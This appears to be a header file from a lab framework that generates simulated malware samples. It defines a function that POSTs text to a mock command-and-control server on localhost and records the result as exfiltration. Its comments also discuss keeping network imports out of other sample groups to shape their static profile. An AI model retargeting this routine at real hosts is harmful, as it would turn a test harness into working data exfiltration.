/*
 * effect_net.h — Network effect primitives (opt-in include)
 *
 * Only network groups (g5 exfil, g6 C2) include this header: it references
 * wininet APIs directly, so including it adds wininet imports to the IAT.
 * Keep it OUT of g1–g4 to preserve their non-network static profile.
 *
 * effect_exfil_to_c2():
 *   HTTP POST <text> to the mock C2 (http://127.0.0.1:8002/recon) and confirm
 *   the round-trip by reading the response.  ANY HTTP 200 response counts —
 *   the mock C2's response body is not validated (it is a g6 proof line).
 *   Records EFFECT_DATA_EXFILTRATED on success.
 *
 * Safety: localhost only, no TLS, never executes the response.
 */

#ifndef C1_EFFECT_NET_H
#define C1_EFFECT_NET_H

#include <wininet.h>
#include "effect.h"

#define EFFECT_C2_HOST  "127.0.0.1"
#define EFFECT_C2_PORT  8002
#define EFFECT_C2_PATH  "/recon"

static int effect_exfil_to_c2(const char *sample_id,
                              const char *text, size_t len) {
    HINTERNET hInternet = NULL, hConnect = NULL, hRequest = NULL;
    char headers[128];
    char recvBuf[256];
    DWORD bytesRead = 0, sent = 0;
    int rc = -1;

    hInternet = InternetOpenA("C1Effect/1.0", INTERNET_OPEN_TYPE_DIRECT,
                              NULL, NULL, 0);
    if (!hInternet) goto cleanup;

    hConnect = InternetConnectA(hInternet, EFFECT_C2_HOST,
                                (INTERNET_PORT)EFFECT_C2_PORT, NULL, NULL,
                                INTERNET_SERVICE_HTTP, 0, 0);
    if (!hConnect) goto cleanup;

    hRequest = HttpOpenRequestA(hConnect, "POST", EFFECT_C2_PATH,
                                NULL, NULL, NULL, 0, 0);
    if (!hRequest) goto cleanup;

    snprintf(headers, sizeof(headers),
             "Content-Type: text/plain\r\nContent-Length: %lu\r\n",
             (unsigned long)len);
    if (!HttpSendRequestA(hRequest, headers, (DWORD)strlen(headers),
                          (LPVOID)text, (DWORD)len))
        goto cleanup;

    /* Round-trip proof: read the server response (any body, any id). */
    if (!InternetReadFile(hRequest, recvBuf, sizeof(recvBuf) - 1, &bytesRead))
        goto cleanup;
    if (bytesRead == 0)
        goto cleanup;

    if (effect_append_outcome(sample_id, EFFECT_DATA_EXFILTRATED) == 0)
        rc = 0;

cleanup:
    if (hRequest)  InternetCloseHandle(hRequest);
    if (hConnect)  InternetCloseHandle(hConnect);
    if (hInternet) InternetCloseHandle(hInternet);
    return rc;
}

#endif /* C1_EFFECT_NET_H */
